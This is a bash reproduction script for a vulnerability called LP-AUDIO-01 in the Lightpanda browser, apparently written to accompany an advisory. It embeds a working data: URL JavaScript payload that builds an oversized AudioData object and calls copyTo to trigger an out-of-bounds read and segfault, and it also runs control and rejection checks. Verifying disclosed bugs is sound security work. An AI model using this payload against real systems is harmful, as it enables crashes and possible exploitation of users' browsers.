#!/bin/bash
# LP-AUDIO-01 end-to-end verification. usage: ./reproduce.sh [lightpanda-binary]
# No HTTP server, no accounts, no dependencies beyond coreutils + the binary.
set -u
BIN=${1:-lightpanda}
PAY='data:text/html,<script>new AudioData({format:"f32-planar",sampleRate:8000,numberOfFrames:2147483648,numberOfChannels:2147483648,timestamp:0,data:new ArrayBuffer(0)}).copyTo(new ArrayBuffer(4),{planeIndex:2147483647,frameCount:1})</script>'
CTRL='data:text/html,<script>document.title="OK";new AudioData({format:"f32-planar",sampleRate:8000,numberOfFrames:2147483648,numberOfChannels:2147483648,timestamp:0,data:new ArrayBuffer(0)})</script>'
REJECT='data:text/html,<script>try{new AudioData({format:"f32-planar",sampleRate:8000,numberOfFrames:2147483648,numberOfChannels:1073741824,timestamp:0,data:new ArrayBuffer(0)});document.title="ACCEPTED"}catch(e){document.title="REJECTED "+e.name}</script>'

command -v "$BIN" >/dev/null 2>&1 || [ -x "$BIN" ] || { echo "FATAL: no such binary: $BIN" >&2; exit 2; }
echo "binary:  $BIN"
"$BIN" version 2>&1 | head -1 | sed 's/^/version: /'

run() { timeout 20 "$BIN" fetch --dump html --terminate-ms 6000 "$1" >/tmp/lp-repro.out 2>&1; echo $?; }

fail=0
for i in 1 2 3; do
  rc=$(run "$PAY")
  addr=$(grep -o 'address: 0x[0-9a-f]*' /tmp/lp-repro.out | head -1)
  if [ "$rc" = 139 ] && [ "$addr" = "address: 0xfffffffdffffffff" ]; then
    echo "crash run$i: PASS rc=139 $addr"
  else
    echo "crash run$i: FAIL rc=$rc ${addr:-no-address}"; fail=1
  fi
done

rc=$(run "$CTRL"); title=$(grep -o '<title>[^<]*' /tmp/lp-repro.out | head -1)
if [ "$rc" = 0 ] && [ "$title" = "<title>OK" ]; then echo "control (no copyTo): PASS rc=0 title=OK"
else echo "control (no copyTo): FAIL rc=$rc title=${title:-none}"; fail=1; fi

rc=$(run "$REJECT"); title=$(grep -o '<title>[^<]*' /tmp/lp-repro.out | head -1)
if [ "$rc" = 0 ] && [ "$title" = "<title>REJECTED TypeError" ]; then echo "reject 2^31x2^30: PASS rc=0 title=REJECTED TypeError"
else echo "reject 2^31x2^30: FAIL rc=$rc title=${title:-none}"; fail=1; fi

if [ "$fail" = 0 ]; then
  echo "VERDICT: PASS - LP-AUDIO-01 reproduced (empty 2^62-sample AudioData, OOB read at data_ptr-8GiB)"
else
  echo "VERDICT: FAIL - binary does not match the advisory behavior"; exit 1
fi
